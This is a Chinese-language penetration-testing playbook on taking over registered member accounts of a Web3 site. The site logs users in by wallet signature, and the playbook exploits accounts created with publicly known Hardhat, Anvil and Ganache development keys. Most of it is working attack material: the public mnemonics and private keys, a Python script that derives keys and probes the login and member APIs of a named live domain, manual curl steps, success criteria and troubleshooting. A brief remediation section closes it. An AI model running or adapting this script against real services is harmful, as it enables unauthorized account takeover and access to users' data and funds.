# 公开开发默认私钥 → SIWE 登录接管已注册会员账户

## 原理

Web3 站点常允许「钱包地址自注册」，凭据就是一次 EIP-191 个人签名。
若平台把 **Hardhat / Anvil / Ganache 等公开测试助记词派生出的地址**当成真实用户写进生产库
（常见来源：开发自测账号、demo 种子数据、合约部署者地址、空投/脚本批量注册），
那么该地址的私钥是全网公开常量 —— 任何人无需任何秘密即可离线复现签名，拿到该地址的登录态。

关键区分：**这不是验签实现缺陷**。后端确实独立 ecrecover 校验并把 JWT 的 `sub` 绑定到签名地址
（本次实测：换一个未注册的公开私钥地址，verify 一样成功但业务接口 404）。
缺陷在于**身份凭据本身公开**，认证链路对这类地址形同虚设。
因此汇报时不要说「签名校验绕过」，要说「以公开私钥注册的生产会员账户可被任意人接管」。

## 公开常量

Hardhat / Foundry(anvil) 默认助记词：

```
test test test test test test test test test test test junk
```

实测用到的两个派生账户：

| i | 地址 | 私钥 |
|---|------|------|
| 0 | 0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266 | 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 |
| 1 | 0x70997970C51812dc3A010C7d01b50e0d17dc79C8 | 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d |

其余 i 不必背表，现场派生即可：

```python
from eth_account import Account
Account.enable_unaudited_hdwallet_features()
m = "test test test test test test test test test test test junk"
for i in range(20):
    a = Account.from_mnemonic(m, account_path=f"m/44'/60'/0'/0/{i}")
    print(i, a.address, a.key.hex())
```

同族其它可直接试的公开助记词（派生方式同上）：
Ganache 默认 `myth like bonus scare over problem client lizard pioneer submit female collect`；
Truffle/Geth dev 账号、各类教程里的 `0x4c0883a6…`（"test test test…" 之外常见的示例私钥）都值得列入字典。

## 步骤

1. `GET /api/siwe/nonce` → 拿一次性 nonce（本次返回 `text/plain` 的 96 位 hex，不是 JSON）。
2. 本地按前端模板拼 EIP-4361 题面，用公开私钥 `personal_sign`（EIP-191 `encode_defunct`）。
3. `POST /api/siwe/verify {"message":..,"signature":..}` → 拿 `token`（HS256，payload `typ=member`、`sub=<地址小写>`）。
4. `GET /api/members/<地址>` 带 `Authorization: Bearer <token>` 回读业务数据。
5. **必做阴性对照**：换一个同样公开但未注册的地址走同一流程 —— verify 应仍 200，业务接口应 404 `{"error":"not a member"}`。

## 脚本

```python
#!/usr/bin/env python3
"""公开开发默认私钥 → SIWE 登录；逐个 i 试探是否命中已注册会员。
pip install eth-account requests
"""
import datetime, json, sys
import requests
from eth_account import Account
from eth_account.messages import encode_defunct
Account.enable_unaudited_hdwallet_features()
requests.packages.urllib3.disable_warnings()

BASE        = "https://api.spartanar.org"          # 改：API 根
DOMAIN      = "spartanar.org"                      # 改：EIP-4361 首行域名（常与站点域一致）
URI         = "https://spartanar.org"              # 改
CHAIN_ID    = 6714                                 # 改：题面里的 Chain ID
NONCE_PATH  = "/api/siwe/nonce"
VERIFY_PATH = "/api/siwe/verify"
MEMBER_PATH = "/api/members/{addr}"                # 改：任意需登录的业务接口
STATEMENT   = "Sign in to verify your wallet and view your account data."

MNEMONICS = [
    "test test test test test test test test test test test junk",                      # hardhat / anvil
    "myth like bonus scare over problem client lizard pioneer submit female collect",   # ganache
]
EXTRA_KEYS = [
    (1, "0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d"),  # hardhat i=1
]

def build_message(addr, nonce):
    # 必须与前端 byte-for-byte 一致：换行、空行、statement 句、Issued At 格式
    issued = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000Z")
    return (
        f"{DOMAIN} wants you to sign in with your Ethereum account:\n"
        f"{addr}\n\n"
        f"{STATEMENT}\n\n"
        f"URI: {URI}\n"
        f"Version: 1\n"
        f"Chain ID: {CHAIN_ID}\n"
        f"Nonce: {nonce}\n"
        f"Issued At: {issued}"
    )

def probe(s, label, pk):
    acct = Account.from_key(pk)
    addr = acct.address
    r = s.get(BASE + NONCE_PATH, timeout=20)
    if r.status_code != 200:
        print(f"[{label}] nonce {r.status_code} {r.text[:120]}"); return False
    nonce = r.text.strip().strip('"')          # text/plain 或 {"nonce":".."} 都兼容
    msg = build_message(addr, nonce)
    sig = Account.sign_message(encode_defunct(text=msg), private_key=pk).signature.hex()
    sig = sig if sig.startswith("0x") else "0x" + sig
    r = s.post(BASE + VERIFY_PATH, json={"message": msg, "signature": sig}, timeout=20)
    print(f"[{label}] {addr} verify -> {r.status_code}")
    if r.status_code != 200:
        print("    ", r.text[:200]); return False
    token = r.json().get("token")
    if token:
        p = token.split(".")[1]; p += "=" * (-len(p) % 4)
        print("     jwt:", json.dumps(json.loads(__import__("base64").urlsafe_b64decode(p))))
    h = {"Authorization": f"Bearer {token}"}
    r2 = s.get(BASE + MEMBER_PATH.format(addr=addr.lower()), headers=h, timeout=20)
    print(f"     member -> {r2.status_code} {r2.text[:400]}")
    return r2.status_code == 200 and "not a member" not in r2.text.lower()

def main():
    s = requests.Session(); s.trust_env = False      # 关掉环境代理，避免假 401
    s.verify = False
    s.headers.update({"User-Agent": "Mozilla/5.0", "Accept": "application/json"})
    hits = []
    for label, pk in EXTRA_KEYS:
        if probe(s, f"hardhat-{label}", pk): hits.append(label)
    for mi, m in enumerate(MNEMONICS):
        for i in range(20):
            a = Account.from_mnemonic(m, account_path=f"m/44'/60'/0'/0/{i}")
            if probe(s, f"m{mi}-i{i}", a.key.hex()): hits.append(f"m{mi}-i{i}")
    print("HITS:", hits)

if __name__ == "__main__":
    main()
```

## 手工四发（最小复现）

```
T=https://api.spartanar.org
# 1) nonce
curl -sS --noproxy '*' "$T/api/siwe/nonce"
# 2) 本地签名（用上面的 build_message + eth_account），得到 msg.json / sig.hex
# 3) verify
curl -sS --noproxy '*' -X POST "$T/api/siwe/verify" -H 'Content-Type: application/json' \
     -d @<(python3 -c 'import json;print(json.dumps({"message":open("msg.txt").read(),"signature":open("sig.txt").read().strip()}))')
# 4) 回读会员
curl -sS --noproxy '*' "$T/api/members/0x70997970c51812dc3a010c7d01b50e0d17dc79c8" \
     -H "Authorization: Bearer <token>"
```

## 判据

- 成立：公开私钥 `verify` 200，JWT `sub` == 该地址，且业务接口返回**真实账户数据**（例：`level=91`、`referrer`、`joinedBlock`、`joinedAt`），同时**另一个未注册的公开地址**同样 verify 200 但业务接口 404 `not a member`。
- 不成立：业务接口对该地址 404 / `not a member` / 空壳默认值 → 只是地址未注册，不是漏洞。
- 别有洞天：同 token 能读到等级快照、上级/团队、业绩、入金记录等字段 → 按数据面继续推进（BOLA/资金面），但不要越过只读边界。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| verify 401 `invalid signature` | 题面与服务端重建的文本不一致：域名、statement 句、URI、Chain ID、`Issued At` 毫秒/时区格式、行尾 CRLF。先从**前端 bundle** 或 nonce 接口（若返回整段 message）取模板后逐字节对齐 |
| verify 400/422 | 字段名不同（`signature`/`sig`/`signedMessage`）、或用 EIP-712 而非 EIP-191 |
| 第一次 200，重试 401 | nonce 一次性/带 TTL，每次试探重新取 |
| 本机代理下全是 401/TLS EOF | 代理按 Host 分流或改写请求：`curl --noproxy '*'`、`requests trust_env=False` |
| verify 200 但业务接口 404 | 地址未注册（正常），换下一个 i 或用「反向交集」法先筛 |
| 只知道地址不知道私钥 | 不要暴力破解 —— 直接做「平台公开地址集合 ∩ 已知公开助记词地址集合」的交集 |

## 反向交集法（更快）

不必从 i=0 盲试。先从目标公开面拿到地址集合：
排行榜/会员列表/邀请关系接口、`eth_getLogs` 里合约的 `Transfer`/`Registered` 事件、合约 `owner()`、
前端 bundle 里的 demo 地址。再本地派生 Hardhat/Anvil/Ganache 前 20 个地址，两边取交集 —— 命中的地址直接按上面流程登录。

## 修复视角

- 生产环境禁止将测试助记词派生地址注册为真实会员：注册/绑定环节做**公开已知私钥地址黑名单**（Hardhat/Anvil/Ganache/Truffle 派生表 + 常见教程私钥）。
- 会员资金动作不应仅凭地址签名授权；对高风险操作叠加二次因子（邮箱/OTP/设置交易密码）并绑定不可公开的凭据。
- 日志侧可回溯：对上述地址的历史登录与资金操作做审计。
